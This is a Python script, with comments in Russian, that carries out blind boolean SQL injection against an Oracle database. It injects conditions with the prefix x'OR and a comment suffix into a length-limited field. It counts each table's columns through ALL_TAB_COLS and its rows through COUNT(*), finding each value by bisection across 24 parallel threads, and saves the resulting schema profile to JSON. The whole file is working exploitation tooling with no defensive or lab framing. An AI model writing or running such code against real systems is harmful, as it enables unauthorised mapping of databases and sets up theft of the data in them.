"""Профиль схемы: имена таблиц, счётчики колонок и строк.

Имена таблиц берутся из перебора префиксов (meta_tables.py). Для каждой
таблицы снимаются два счётчика через слепой канал:

  * число колонок — ALL_TAB_COLS по имени таблицы;
  * число строк — сам счётчик по таблице.

Счётчик читается бисекцией: условие «счётчик не больше N» монотонно по N,
поэтому точное значение находится за ~log2(N) проб.

    python3 schema_profile.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
DATA = '/vercel/share/v0-project/data/grp'
WORKERS = 24


def check(cond, tries=6):
    """Проба с повтором: оборванный запрос не должен читаться как ложь."""
    if len(PREFIX + cond + SUFFIX) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(PREFIX + cond + SUFFIX))
    for _ in range(tries):
        value = truth(cond, anchored=False)
        if value is not None:
            return value
        time.sleep(0.5)
    raise RuntimeError('проба без ответа: %s' % cond[:70])


def count_by_bisect(base, upper):
    """Точное значение счётчика base (условие «не больше N»)."""
    lo, hi = 0, upper
    while lo < hi:
        mid = (lo + hi) // 2
        cond = '%s BETWEEN 0 AND %d' % (base, mid)
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            raise ValueError('условие не помещается в лимит поля (%d B)' % len(PREFIX + cond + SUFFIX))
        if check(cond):
            hi = mid
        else:
            lo = mid + 1
    return lo


def columns_of(table):
    base = "(SELECT COUNT(*) FROM ALL_TAB_COLS WHERE TABLE_NAME='%s')" % table
    return count_by_bisect(base, 400)


def rows_of(table):
    base = "(SELECT COUNT(*) FROM %s)" % table
    return count_by_bisect(base, 20000000)


def main():
    names = json.load(open(os.path.join(DATA, 'schema_tables.json'), encoding='utf-8'))['tables']
    print('таблиц: %d' % len(names), flush=True)

    def one(table):
        try:
            return table, columns_of(table), rows_of(table)
        except Exception as exc:  # noqa: BLE001
            print('  %s: ошибка %s' % (table, str(exc)[:60]), flush=True)
            return table, None, None

    out = {}
    path = os.path.join(DATA, 'schema_profile.json')
    if os.path.exists(path):
        try:
            out = json.load(open(path, encoding='utf-8')).get('tables', {})
        except ValueError:
            out = {}
    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        for table, cols, rows in pool.map(one, names):
            out.setdefault(table, {})
            if cols is not None:
                out[table]['columns'] = cols
            if rows is not None:
                out[table]['rows'] = rows
            print('  %-24s колонок %-5s строк %s' % (table, cols, rows), flush=True)
            with open(path, 'w', encoding='utf-8') as fh:
                json.dump({'generatedAt': '2026-12-21', 'tables': out},
                          fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
